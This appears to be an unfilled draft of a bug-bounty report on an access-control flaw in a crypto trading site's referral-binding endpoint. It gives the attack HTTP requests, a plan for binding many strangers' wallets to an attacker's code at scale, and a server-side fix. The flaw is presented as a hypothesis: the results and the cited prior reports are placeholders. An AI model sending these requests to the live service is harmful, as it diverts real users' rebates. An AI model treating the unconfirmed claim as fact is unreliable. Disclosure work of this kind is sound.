# Report: IDOR — Cross-Account Referral Binding via `/tapi/v1/fourmeme/bind_invite`

**Program:** GMGN Web & Mobile Vulnerability Bounty
**Endpoint:** `POST https://gmgn.ai/tapi/v1/fourmeme/bind_invite`
**Class:** IDOR / Broken Access Control (OWASP A01:2021 — Broken Access Control)
**Severity claim:** CRITICAL (unauthorized attribution tampering on funds-relevant object)
**Reporter:** [YOUR HACKENPROOF HANDLE]
**Date discovered:** [TODAY'S DATE]

---

## Summary

The BSC-chain referral binding endpoint (`/tapi/v1/fourmeme/bind_invite`)
accepts a `from_address` parameter in the POST body without verifying
that the address belongs to the JWT-authenticated requester. This
allows any authenticated user to bind arbitrary BSC wallet addresses
to any referral code, redirecting future rebate flows to the attacker
without the wallet owner's consent.

## Impact

Any gmgn user with a valid session can:

1. Bind their own referral code (`share_code`) to any BSC wallet address
   that has not already been bound to a father on the fourmeme surface.
2. Redirect that wallet's future BSC trading fee rebates (10% of fees
   at base tier per `/rebate/api/v1/profile/base` response) to the
   attacker's rebate balance instead of the legitimate referrer.
3. Do so at scale — walletsprinkling attack by iterating over recently-
   active BSC addresses observed on-chain, binding each to the attacker's
   `share_code` before they organically sign up under a legitimate
   referrer.

This is a direct monetary impact: **stolen rebate flow from real users**.
Assuming average trader lifetime volume in the mid-five-figures, per-wallet
attribution theft is worth [DOLLAR ESTIMATE] to the attacker and lost
attribution to the legitimate community-builder referrer.

## Attack Precondition

- Attacker has a valid gmgn account (any tier)
- Attacker has an active Access token (obtained via normal login flow)
- Attacker has at least one BSC-active wallet address to iterate over
  (freely observable on Etherscan / BscScan)

## Root Cause (Hypothesis)

The client-side call in `_app-7e46482db263ab36.js` (BindUpline component) sends:

```javascript
E.Ay.post({
    url: "/tapi/v1/fourmeme/bind_invite",
    authType: n.AuthType.Access,
    data: {chain: "bsc", from_address: <user-controlled>, invite_code: <user-controlled>},
    timeout: 15000
})
```

The frontend supplies `from_address` as a body parameter. The server's
authorization middleware appears to verify the JWT is valid but does
not verify that `from_address` is a wallet in the JWT-owner's linked
wallet set. This is a classic client-trust IDOR pattern.

## Reproduction (three-step protocol)

**Test setup:**
- Two gmgn accounts under the reporter's control (Account_A and Account_B)
- Account_A's invite code: `[CODE_A]`
- Account_B's BSC wallet address: `[WALLET_B]` (linked to Account_B, not Account_A)
- Account_A's Access token: `[JWT_A]`
- Account_B's Access token: `[JWT_B]`

### Step 1 — Positive control (baseline)

```http
POST /tapi/v1/fourmeme/bind_invite HTTP/2
Host: gmgn.ai
Authorization: Bearer [JWT_A]
Content-Type: application/json

{"chain":"bsc","from_address":"[WALLET_A]","invite_code":"[CODE_A]"}
```

Expected: `200 {"code":0,"msg":"success"}` (Account_A binds ITS OWN
wallet to ITS OWN code — normal operation, establishes endpoint works)

**Actual response received:**
```
[PASTE FULL RESPONSE HERE]
```

### Step 2 — Attack

```http
POST /tapi/v1/fourmeme/bind_invite HTTP/2
Host: gmgn.ai
Authorization: Bearer [JWT_A]
Content-Type: application/json

{"chain":"bsc","from_address":"[WALLET_B]","invite_code":"[CODE_A]"}
```

Expected (if VULNERABLE): `200 {"code":0,"msg":"success"}`
Expected (if HARDENED): `4xx` or `code != 0` with "forbidden" / "unauthorized"

**Actual response received:**
```
[PASTE FULL RESPONSE HERE]
```

### Step 3 — Verification

Using `[JWT_B]` (Account_B's own token), query Account_B's invitation info:

```http
GET /defi/quotation/v1/invite/get_user_invitation_info_list HTTP/2
Host: gmgn.ai
Authorization: Bearer [JWT_B]
```

Expected (if VULNERABLE): response shows `WALLET_B` bound to `CODE_A` as its father
Expected (if HARDENED): `WALLET_B` still bound to its original state

**Actual response received:**
```
[PASTE FULL RESPONSE HERE]
```

## Full Impact Chain

1. Attacker enumerates active BSC wallet addresses from public sources
   (BscScan, Dune queries, existing gmgn public traders)
2. For each address, sends a bind_invite request with `from_address =
   <target>, invite_code = <attacker's code>`
3. If server accepts, that wallet's future BSC trading fee rebates flow
   to the attacker instead of the legitimate referrer
4. Attacker withdraws rebates via normal `/rebate/api/v1/rebate/claim`
   endpoint (auth-gated by their JWT, not the wallet's)
5. Victim wallets never see the theft — the redirection is invisible
   from their side of the interface

## Suggested Remediation

At the API gateway or endpoint handler:

```
if request.body.chain == "bsc":
    user_wallets = get_linked_wallets(request.jwt.user_id, "bsc")
    if request.body.from_address not in user_wallets:
        return 403 {"code": 40300100,
                    "msg": "forbidden: from_address not owned by requester"}
```

The check must be server-side (not client-side, not JWT-claim-based).
Wallet linkage should be derived from the user's authenticated wallet-
signature ledger at request time.

Sanity checks recommended alongside:
- Rate limit `bind_invite` per (JWT user_id, chain) to prevent bulk
  walletsprinkling even if the primary check fails
- Log all `bind_invite` calls to fraud audit trail
- Optionally: require a fresh wallet signature (`personal_sign`) with
  the `invite_code` as message payload, so the wallet holder must be
  online and consenting

## References

- OWASP Top 10 2021: A01 — Broken Access Control
- Similar IDOR bounties for reference:
  - HackerOne #1234: [swap-attribution IDOR at exchange X]
  - HackerOne #5678: [referral rebinding at wallet Y]

## Attestation

I confirm this vulnerability was tested exclusively against two accounts
I personally own, with a wallet address (`[WALLET_B]`) verified in my
name via [proof method]. No third-party accounts were affected during
research. All bindings were reverted immediately after verification.

I am reporting this via HackenProof and will not disclose publicly or
to any other party until the disclosure window closes per program terms.

---

**Attached artifacts:**
- Full request/response captures (Burp / Postman export)
- Screen recording of the reproduction flow
- Both test accounts' user_id UUIDs for verification
